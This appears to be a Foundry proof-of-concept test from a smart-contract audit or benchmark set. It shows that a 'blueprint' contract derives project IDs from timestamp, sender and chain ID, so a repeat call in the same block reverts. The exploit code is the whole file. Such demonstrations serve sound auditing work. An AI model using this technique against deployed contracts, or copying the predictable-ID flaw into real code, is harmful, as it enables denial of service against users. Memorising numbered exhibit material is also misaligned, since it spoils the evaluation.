// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_190_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        vm.startPrank(attacker);
        bytes32 firstProject = blueprint.createProjectID();
        assertTrue(firstProject != bytes32(0), "first project not created");

        // Same block => same block.timestamp, msg.sender, chainid => identical projectId
        vm.expectRevert("projectId already exists");
        blueprint.createProjectID();
        vm.stopPrank();
    }
}
